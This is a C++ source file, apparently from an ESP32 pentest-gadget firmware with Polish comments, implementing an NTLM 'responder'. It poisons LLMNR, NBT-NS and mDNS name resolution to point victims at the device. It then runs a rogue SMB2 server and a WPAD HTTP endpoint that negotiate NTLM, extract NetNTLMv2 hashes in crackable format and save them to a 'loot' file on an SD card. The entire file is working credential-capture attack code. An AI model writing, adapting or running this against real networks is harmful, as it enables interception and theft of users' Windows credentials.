#include "modules/wifi/NtlmResponder.h"

#include <SD.h>
#include <mbedtls/base64.h>

#include "boruta_config.h"
#include "hal/Hal.h"

static const uint8_t kChallenge[8] = {0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88};

namespace boruta {

static inline uint16_t rd16(const uint8_t* p) { return p[0] | (p[1] << 8); }
static inline uint32_t rd32(const uint8_t* p) { return p[0] | (p[1] << 8) | (p[2] << 16) | ((uint32_t)p[3] << 24); }
static String toHex(const uint8_t* p, int n) {
  static const char* h = "0123456789abcdef";
  String s; s.reserve(n * 2);
  for (int i = 0; i < n; ++i) { s += h[p[i] >> 4]; s += h[p[i] & 0xF]; }
  return s;
}

// Diagnostyka Respondera -> /loot/resp_debug.log (do namierzenia, czemu brak NTLM).
static void respDbg(const String& s) {
  if (!Hal::instance().sdReady()) return;
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  File f = SD.open(String(BORUTA_DIR_LOOT) + "/resp_debug.log", FILE_APPEND);
  if (f) { f.println(String(millis()) + " " + s); f.close(); }
}

void NtlmResponder::pumpLlmnr() {
  int sz = llmnr_.parsePacket();
  if (sz <= 12) return;
  uint8_t buf[256];
  int n = llmnr_.read(buf, sizeof(buf));
  if (n < 17 || n > (int)sizeof(buf) || (buf[2] & 0x80)) return;  // nagłówek(12)+pytanie+trailer(4)
  IPAddress ip = selfIp_;
  int qlen = n - 12 - 4;
  if (qlen < 1) return;
  // Bufor i twarde sprawdzenie granic: echo zapytania (n) + kopia pytania (qlen)
  // + rekord odpowiedzi A (14). Bez tego spreparowany/duży pakiet LLMNR przepełniał
  // stos (zapis poza buforem) — wyzwalane zdalnie z sieci.
  uint8_t out[600]; int o = 0;
  if ((size_t)(n + qlen + 14) > sizeof(out)) return;
  memcpy(out, buf, n); o = n;
  out[2] = 0x80; out[3] = 0x00; out[6] = 0x00; out[7] = 0x01;
  memcpy(out + o, buf + 12, qlen); o += qlen;
  out[o++] = 0x00; out[o++] = 0x01; out[o++] = 0x00; out[o++] = 0x01;
  out[o++] = 0; out[o++] = 0; out[o++] = 0; out[o++] = 30;
  out[o++] = 0x00; out[o++] = 0x04;
  out[o++] = ip[0]; out[o++] = ip[1]; out[o++] = ip[2]; out[o++] = ip[3];
  llmnr_.beginPacket(llmnr_.remoteIP(), llmnr_.remotePort());
  llmnr_.write(out, o); llmnr_.endPacket();
  ++poisoned_;
}

void NtlmResponder::pumpNbtns() {
  int sz = nbtns_.parsePacket();
  if (sz < 50) return;
  uint8_t buf[128];
  int n = nbtns_.read(buf, sizeof(buf));
  if (n < 50 || n > (int)sizeof(buf) || (buf[2] & 0x80)) return;
  IPAddress ip = selfIp_;
  // Bufor większy od zapytania o rekord odpowiedzi (12 B dołączane) + twardy guard —
  // inaczej zapytanie NBT-NS bliskie 128 B przepełniało out[] na stosie (zdalnie).
  uint8_t out[160]; int o = 0;
  if ((size_t)(n + 12) > sizeof(out)) return;
  memcpy(out, buf, n); o = n;
  out[2] = 0x85; out[3] = 0x00; out[4] = 0x00; out[5] = 0x00; out[6] = 0x00; out[7] = 0x01;
  out[o++] = 0x00; out[o++] = 0x00; out[o++] = 0x00; out[o++] = 30;
  out[o++] = 0x00; out[o++] = 0x06; out[o++] = 0x00; out[o++] = 0x00;
  out[o++] = ip[0]; out[o++] = ip[1]; out[o++] = ip[2]; out[o++] = ip[3];
  nbtns_.beginPacket(nbtns_.remoteIP(), nbtns_.remotePort());
  nbtns_.write(out, o); nbtns_.endPacket();
  ++poisoned_;
}

// Zatruwanie mDNS (port 5353): na zapytanie odpowiadamy rekordem A = selfIp. Format
// DNS jak LLMNR; różnice: flagi odpowiedzi 0x84 (QR+AA), odpowiedź unicast do pytającego.
// Te same TWARDE guardy granic bufora co w LLMNR (pakiet z sieci = niezaufany).
void NtlmResponder::pumpMdns() {
  int sz = mdns_.parsePacket();
  if (sz <= 12) return;
  uint8_t buf[256];
  int n = mdns_.read(buf, sizeof(buf));
  if (n < 17 || n > (int)sizeof(buf) || (buf[2] & 0x80)) return;   // tylko zapytania (QR=0)
  IPAddress ip = selfIp_;
  int qlen = n - 12 - 4;
  if (qlen < 1) return;
  uint8_t out[600]; int o = 0;
  if ((size_t)(n + qlen + 14) > sizeof(out)) return;
  memcpy(out, buf, n); o = n;
  out[2] = 0x84; out[3] = 0x00; out[6] = 0x00; out[7] = 0x01;      // QR+AA, ANCOUNT=1
  memcpy(out + o, buf + 12, qlen); o += qlen;                      // nazwa = nazwa z pytania
  out[o++] = 0x00; out[o++] = 0x01; out[o++] = 0x00; out[o++] = 0x01;   // type A, class IN
  out[o++] = 0; out[o++] = 0; out[o++] = 0; out[o++] = 30;         // TTL
  out[o++] = 0x00; out[o++] = 0x04;                               // RDLENGTH
  out[o++] = ip[0]; out[o++] = ip[1]; out[o++] = ip[2]; out[o++] = ip[3];
  mdns_.beginPacket(mdns_.remoteIP(), mdns_.remotePort());
  mdns_.write(out, o); mdns_.endPacket();
  ++poisoned_;
}

static bool extractNtlmv2(const uint8_t* m, int n, String& out, String& userOut) {
  int sig = -1;
  for (int i = 0; i + 8 <= n; ++i)
    if (memcmp(m + i, "NTLMSSP\0", 8) == 0) { sig = i; break; }
  if (sig < 0) return false;
  const uint8_t* b = m + sig;
  int blen = n - sig;
  if (blen < 64 || rd32(b + 8) != 3) return false;   // type 3 (AUTH)
  auto field = [&](int at, int& len, int& off) { len = rd16(b + at); off = rd32(b + at + 4); };
  int lmLen, lmOff, ntLen, ntOff, dLen, dOff, uLen, uOff;
  field(0x0C, lmLen, lmOff); field(0x14, ntLen, ntOff); field(0x1C, dLen, dOff); field(0x24, uLen, uOff);
  (void)lmLen; (void)lmOff;
  // Offsety/długości pochodzą z pakietu (rd32 -> int może wyjść ujemny lub ogromny).
  // Walidujemy zakres w int64, by b+off nigdy nie wskazało poza bufor.
  if (ntLen < 16 || dLen < 0 || uLen < 0) return false;
  if (ntOff < 0 || dOff < 0 || uOff < 0) return false;
  if ((int64_t)ntOff + ntLen > blen) return false;
  if ((int64_t)dOff + dLen > blen || (int64_t)uOff + uLen > blen) return false;
  auto utf16 = [&](int off, int len) { String s; for (int i = 0; i + 1 < len; i += 2) s += (char)b[off + i]; return s; };
  String domain = utf16(dOff, dLen), user = utf16(uOff, uLen);
  const uint8_t* nt = b + ntOff;
  out = user + "::" + domain + ":" + toHex(kChallenge, 8) + ":" + toHex(nt, 16) + ":" + toHex(nt + 16, ntLen - 16);
  userOut = (domain.length() ? domain + "\\" : "") + user;
  return true;
}

// --- minimalny serwer SMB2 do przechwytu NetNTLMv2 (VERIFY, od zera) ---
// Dialog: klient NEGOTIATE -> my NEGOTIATE resp; klient SESSION_SETUP(NTLM type1)
// -> my SESSION_SETUP resp STATUS_MORE_PROCESSING_REQUIRED + NTLM type2 (challenge);
// klient SESSION_SETUP(NTLM type3) -> wyciągamy hash. Brak SPNEGO: pusta security
// buffer w NEGOTIATE wymusza u Windows surowe NTLMSSP (prostsze do obsłużenia).

// Nagłówek SMB2 (64 B). status/cmd little-endian, MessageId echo, Flags=SERVER_TO_REDIR.
static int smb2Header(uint8_t* o, uint16_t cmd, uint32_t status,
                      const uint8_t* msgId, const uint8_t* sessId) {
  memset(o, 0, 64);
  o[0] = 0xFE; o[1] = 'S'; o[2] = 'M'; o[3] = 'B';
  o[4] = 64; o[5] = 0;                                   // StructureSize
  o[8] = status & 0xFF; o[9] = (status >> 8) & 0xFF;
  o[10] = (status >> 16) & 0xFF; o[11] = (status >> 24) & 0xFF;
  o[12] = cmd & 0xFF; o[13] = (cmd >> 8) & 0xFF;
  o[14] = 1;                                             // CreditResponse
  o[16] = 1;                                             // Flags = SERVER_TO_REDIR
  memcpy(o + 24, msgId, 8);                              // MessageId (echo)
  if (sessId) memcpy(o + 40, sessId, 8);                 // SessionId
  return 64;
}

static int smb2NegotiateResp(uint8_t* o) {
  int n = 0; memset(o, 0, 72);
  o[n++] = 65; o[n++] = 0;        // StructureSize=65
  o[n++] = 1;  o[n++] = 0;        // SecurityMode = SIGNING_ENABLED
  o[n++] = 0x02; o[n++] = 0x02;   // DialectRevision = 0x0202 (SMB 2.0.2)
  o[n++] = 0;  o[n++] = 0;        // Reserved
  for (int i = 0; i < 16; ++i) o[n++] = 0x22;            // ServerGuid
  o[n++] = 0; o[n++] = 0; o[n++] = 0; o[n++] = 0;        // Capabilities
  o[n++] = 0; o[n++] = 0; o[n++] = 0x10; o[n++] = 0;     // MaxTransactSize
  o[n++] = 0; o[n++] = 0; o[n++] = 0x10; o[n++] = 0;     // MaxReadSize
  o[n++] = 0; o[n++] = 0; o[n++] = 0x10; o[n++] = 0;     // MaxWriteSize
  for (int i = 0; i < 8; ++i) o[n++] = 0;                // SystemTime
  for (int i = 0; i < 8; ++i) o[n++] = 0;                // ServerStartTime
  o[n++] = 0; o[n++] = 0;         // SecurityBufferOffset = 0
  o[n++] = 0; o[n++] = 0;         // SecurityBufferLength = 0
  o[n++] = 0; o[n++] = 0; o[n++] = 0; o[n++] = 0;        // NegotiateContextOffset
  return n;                                              // 64
}

// NTLMSSP CHALLENGE (type 2) z naszym stałym challenge i TargetInfo (AV pairs).
static int ntlmType2(uint8_t* o) {
  const uint8_t nm[12] = {'B',0,'O',0,'R',0,'U',0,'T',0,'A',0};  // "BORUTA" UTF-16LE
  int n = 0;
  memcpy(o, "NTLMSSP\0", 8); n = 8;
  o[n++] = 2; o[n++] = 0; o[n++] = 0; o[n++] = 0;        // Type 2
  // TargetName fields (len, maxlen, offset=48)
  o[n++] = 12; o[n++] = 0; o[n++] = 12; o[n++] = 0; o[n++] = 48; o[n++] = 0; o[n++] = 0; o[n++] = 0;
  // NegotiateFlags = 0x008A0201 (UNICODE|NTLM|EXT_SEC|TARGET_INFO|TARGET_TYPE_SERVER)
  o[n++] = 0x01; o[n++] = 0x02; o[n++] = 0x8A; o[n++] = 0x00;
  memcpy(o + n, kChallenge, 8); n += 8;                  // ServerChallenge
  for (int i = 0; i < 8; ++i) o[n++] = 0;                // Reserved
  // TargetInfo fields (len=36, maxlen=36, offset=60)
  o[n++] = 36; o[n++] = 0; o[n++] = 36; o[n++] = 0; o[n++] = 60; o[n++] = 0; o[n++] = 0; o[n++] = 0;
  // [48] TargetName payload
  memcpy(o + n, nm, 12); n += 12;
  // [60] TargetInfo (AV pairs): NbDomain, NbComputer, EOL
  o[n++] = 0x02; o[n++] = 0x00; o[n++] = 12; o[n++] = 0; memcpy(o + n, nm, 12); n += 12;  // MsvAvNbDomainName
  o[n++] = 0x01; o[n++] = 0x00; o[n++] = 12; o[n++] = 0; memcpy(o + n, nm, 12); n += 12;  // MsvAvNbComputerName
  o[n++] = 0x00; o[n++] = 0x00; o[n++] = 0x00; o[n++] = 0x00;                             // EOL
  return n;                                              // 96
}

static int smb2SessionResp(uint8_t* o, const uint8_t* ntlm, int ntlmLen) {
  int n = 0;
  o[n++] = 9; o[n++] = 0;                                // StructureSize=9
  o[n++] = 0; o[n++] = 0;                                // SessionFlags
  uint16_t off = 64 + 8;                                 // security buffer offset od nagłówka
  o[n++] = off & 0xFF; o[n++] = (off >> 8) & 0xFF;
  o[n++] = ntlmLen & 0xFF; o[n++] = (ntlmLen >> 8) & 0xFF;
  memcpy(o + n, ntlm, ntlmLen); n += ntlmLen;
  return n;
}

// Typ wiadomości NTLMSSP w buforze (1=NEGOTIATE,2=CHALLENGE,3=AUTH), -1 brak.
static int ntlmTypeOf(const uint8_t* m, int n) {
  for (int i = 0; i + 12 <= n; ++i)
    if (memcmp(m + i, "NTLMSSP\0", 8) == 0) return (int)rd32(m + i + 8);
  return -1;
}

static void sendSmb(WiFiClient& c, const uint8_t* body, int len) {
  uint8_t nb[4] = {0, (uint8_t)((len >> 16) & 0xFF), (uint8_t)((len >> 8) & 0xFF), (uint8_t)(len & 0xFF)};
  c.write(nb, 4); c.write(body, len);
}

void NtlmResponder::pumpSmb() {
  WiFiClient c = smb_.accept();      // (dawniej available(); accept() w nowszym API)
  if (!c) return;
  c.setTimeout(3000);
  uint32_t start = millis();
  const uint8_t sessId[8] = {1, 0, 0, 0, 0, 0, 0, 0};
  respDbg("SMB conn " + c.remoteIP().toString());

  while (c.connected() && millis() - start < 8000) {
    if (c.available() < 4) { delay(5); continue; }
    uint8_t nb[4]; if (c.read(nb, 4) != 4) break;
    int mlen = (nb[1] << 16) | (nb[2] << 8) | nb[3];
    if (mlen <= 0 || mlen > 2048) { respDbg("SMB bad mlen " + String(mlen)); break; }
    uint8_t msg[2048]; int got = 0;
    while (got < mlen && c.connected() && millis() - start < 8000) {
      int r = c.read(msg + got, mlen - got); if (r > 0) got += r; else delay(5);
    }
    if (got < mlen) { respDbg("SMB short read"); break; }

    // SMB1 (legacy) "multi-protocol negotiate" (0xFF 'SMB', cmd 0x72) — Windows
    // często zaczyna tak nawet przy docelowym SMB2. Odpowiadamy SMB2 NEGOTIATE
    // (przejście), MessageId=0, i czekamy na SESSION_SETUP.
    if (got >= 8 && msg[0] == 0xFF && msg[1] == 'S' && msg[2] == 'M' && msg[3] == 'B') {
      respDbg("SMB1 negotiate -> SMB2 resp");
      uint8_t resp[320]; const uint8_t zero[8] = {0};
      int hn = smb2Header(resp, 0x0000, 0, zero, nullptr);
      int bn = smb2NegotiateResp(resp + hn);
      sendSmb(c, resp, hn + bn);
      continue;
    }
    if (!(got >= 64 && msg[0] == 0xFE && msg[1] == 'S')) {
      respDbg("SMB non-SMB2 b0=" + String(msg[0], HEX) + " b1=" + String(msg[1], HEX));
      break;
    }

    uint16_t cmd = rd16(msg + 12);
    const uint8_t* msgId = msg + 24;
    uint8_t resp[320];
    respDbg("SMB cmd=" + String(cmd, HEX) + " got=" + got);

    if (cmd == 0x0000) {                         // NEGOTIATE
      int hn = smb2Header(resp, 0x0000, 0, msgId, nullptr);
      int bn = smb2NegotiateResp(resp + hn);
      sendSmb(c, resp, hn + bn);
    } else if (cmd == 0x0001) {                  // SESSION_SETUP
      int t = ntlmTypeOf(msg, got);
      respDbg("SMB session_setup ntlmtype=" + String(t));
      if (t == 1) {                              // type1 -> odeślij challenge (type2)
        uint8_t t2[128]; int t2n = ntlmType2(t2);
        int hn = smb2Header(resp, 0x0001, 0xC0000016, msgId, sessId);  // MORE_PROCESSING_REQUIRED
        int bn = smb2SessionResp(resp + hn, t2, t2n);
        sendSmb(c, resp, hn + bn);
      } else if (t == 3) {                       // type3 -> hash!
        String hash, user;
        bool ok = extractNtlmv2(msg, got, hash, user);
        respDbg(String("SMB TYPE3 extract=") + (ok ? "OK " + user : "FAIL"));
        if (ok) { logHash(hash); lastUser_ = user; ++hashes_; Hal::instance().notifyLoot(); }
        break;
      } else break;
    } else break;
  }
  c.stop();
}

// --- WPAD / HTTP-NTLM ---
static int b64dec(const String& in, uint8_t* out, size_t cap) {
  size_t olen = 0;
  if (mbedtls_base64_decode(out, cap, &olen, (const uint8_t*)in.c_str(), in.length()) != 0) return 0;
  return (int)olen;
}
static String b64enc(const uint8_t* in, int n) {
  uint8_t o[257]; size_t ol = 0;   // +1 na terminator gdy wynik wypełni bufor
  if (mbedtls_base64_encode(o, 256, &ol, in, n) != 0) return "";
  o[ol] = 0;
  return String((const char*)o);
}

void NtlmResponder::pumpHttp() {
  WiFiClient c = http_.accept();
  if (!c) return;
  c.setTimeout(3000);
  uint32_t start = millis();
  respDbg("HTTP conn " + c.remoteIP().toString());

  // HTTP-NTLM to dialog na JEDNYM połączeniu (keep-alive): brak auth -> 401 NTLM;
  // Type1 -> 401 + Type2(challenge); Type3 -> hash + 200 (wpad.dat).
  while (c.connected() && millis() - start < 7000) {
    bool haveReq = false; String auth;
    // czytaj nagłówki do pustej linii
    while (c.connected() && millis() - start < 7000) {
      if (!c.available()) { delay(5); continue; }
      String line = c.readStringUntil('\n');
      line.replace("\r", "");
      if (line.length() == 0) break;                 // koniec nagłówków
      if (!haveReq) haveReq = true;
      if (line.startsWith("Authorization:") && line.indexOf("NTLM ") >= 0)
        auth = line.substring(line.indexOf("NTLM ") + 5);
    }
    if (!haveReq) break;

    int t = -1; uint8_t msg[512]; int mlen = 0;
    auth.trim();
    if (auth.length()) { mlen = b64dec(auth, msg, sizeof(msg)); t = ntlmTypeOf(msg, mlen); }
    respDbg("HTTP ntlmtype=" + String(t));

    if (t == 1) {
      uint8_t t2[128]; int t2n = ntlmType2(t2);
      String b = b64enc(t2, t2n);
      String r = "HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM " + b +
                 "\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n";
      c.print(r);
    } else if (t == 3) {
      String hash, user;
      bool ok = extractNtlmv2(msg, mlen, hash, user);
      respDbg(String("HTTP TYPE3 extract=") + (ok ? "OK " + user : "FAIL"));
      if (ok) { logHash(hash); lastUser_ = user; ++hashes_; Hal::instance().notifyLoot(); }
      const char* body = "function FindProxyForURL(url, host){ return \"DIRECT\"; }";
      String r = String("HTTP/1.1 200 OK\r\nContent-Type: application/x-ns-proxy-autoconfig\r\n"
                        "Content-Length: ") + (int)strlen(body) + "\r\nConnection: close\r\n\r\n" + body;
      c.print(r);
      break;
    } else {
      // brak/niekompletna auth -> poproś o NTLM
      c.print("HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: NTLM\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n");
    }
  }
  c.stop();
}

void NtlmResponder::logHash(const String& line) {
  if (!Hal::instance().sdReady()) return;
  Hal::instance().ensureDir(BORUTA_DIR_LOOT);
  String path = String(BORUTA_DIR_LOOT) + "/ntlmv2.txt";
  // Retry z remountem — po intensywnym WiFi karta bywa "zombie"; bez tego złapany
  // NetNTLMv2 ginął po cichu.
  File f = SD.open(path, FILE_APPEND);
  if (!f && Hal::instance().sdRemount()) f = SD.open(path, FILE_APPEND);
  if (f) { f.println(line); f.close(); }
}

void NtlmResponder::begin(IPAddress selfIp) {
  selfIp_ = selfIp;
  llmnr_.beginMulticast(IPAddress(224, 0, 0, 252), 5355);
  nbtns_.begin(137);
  mdns_.beginMulticast(IPAddress(224, 0, 0, 251), 5353);
  smb_.begin();
  http_.begin();                 // WPAD / HTTP-NTLM
  running_ = true;
}

void NtlmResponder::stop() {
  smb_.stop(); http_.stop(); llmnr_.stop(); nbtns_.stop(); mdns_.stop();
  running_ = false;
}

void NtlmResponder::pump() {
  if (!running_) return;
  pumpLlmnr(); pumpNbtns(); pumpMdns(); pumpSmb(); pumpHttp();
}

}  // namespace boruta
